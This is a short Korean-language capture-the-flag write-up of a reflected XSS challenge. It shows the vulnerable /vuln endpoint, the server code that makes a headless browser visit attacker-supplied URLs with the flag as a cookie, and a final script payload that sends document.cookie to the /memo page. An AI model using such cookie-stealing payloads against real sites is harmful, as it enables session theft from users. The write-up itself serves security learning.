`PoC`

<img width="745" height="122" alt="캡2처" src="https://github.com/user-attachments/assets/c62902a9-0808-4432-b0bd-acf27d08a892" />
/vuln?param="문자열" 문자열이 필터링 없이 그대로 출력

<img width="1251" height="262" alt="캡처" src="https://github.com/user-attachments/assets/07d26327-0392-45e7-a4d8-8b54c115b199" />
/vuln?param= "" Reflected Xss 취약점 존재

<img width="1189" height="273" alt="캡3처" src="https://github.com/user-attachments/assets/e2946b7c-7423-4fbe-8128-8f6959301052" />
/memo?memo="문자열" 문자열이 메모됨


`서버 내부`
```python
@app.route("/flag", methods=["GET", "POST"])
def flag():
    if request.method == "GET":
        return render_template("flag.html")
    elif request.method == "POST":
        param = request.form.get("param")
        if not check_xss(param, {"name": "flag", "value": FLAG.strip()}):
            return '<script>alert("wrong??");history.go(-1);</script>'

        return '<script>alert("good");history.go(-1);</script>'
```
/flag는 입력값이 check_xss함수에 전달되고


```python
def check_xss(param, cookie={"name": "name", "value": "value"}):
    url = f"http://127.0.0.1:8000/vuln?param={urllib.parse.quote(param)}"
    return read_url(url, cookie)
```
check_xss 함수로 악성 스크립트를 포함하는 url을 생성할 수 있다.


```python
def read_url(url, cookie={"name": "name", "value": "value"}):
    cookie.update({"domain": "127.0.0.1"})
    try:
        service = Service(executable_path="/chromedriver")
        options = webdriver.ChromeOptions()
        for _ in [
            "headless",
            "window-size=1920x1080",
            "disable-gpu",
            "no-sandbox",
            "disable-dev-shm-usage",
        ]:
            options.add_argument(_)
        driver = webdriver.Chrome(service=service, options=options)
        driver.implicitly_wait(3)
        driver.set_page_load_timeout(3)
        driver.get("http://127.0.0.1:8000/")
        driver.add_cookie(cookie)
        driver.get(url)
    except Exception as e:
        driver.quit()
        # return str(e)
        return False
    driver.quit()
    return True
```

다른 이용자는 `<script>location.href = '/memo?memo=' + document.cookie </script>` 에 의해
자신의 쿠키정보를 /memo에 메모하게된다.
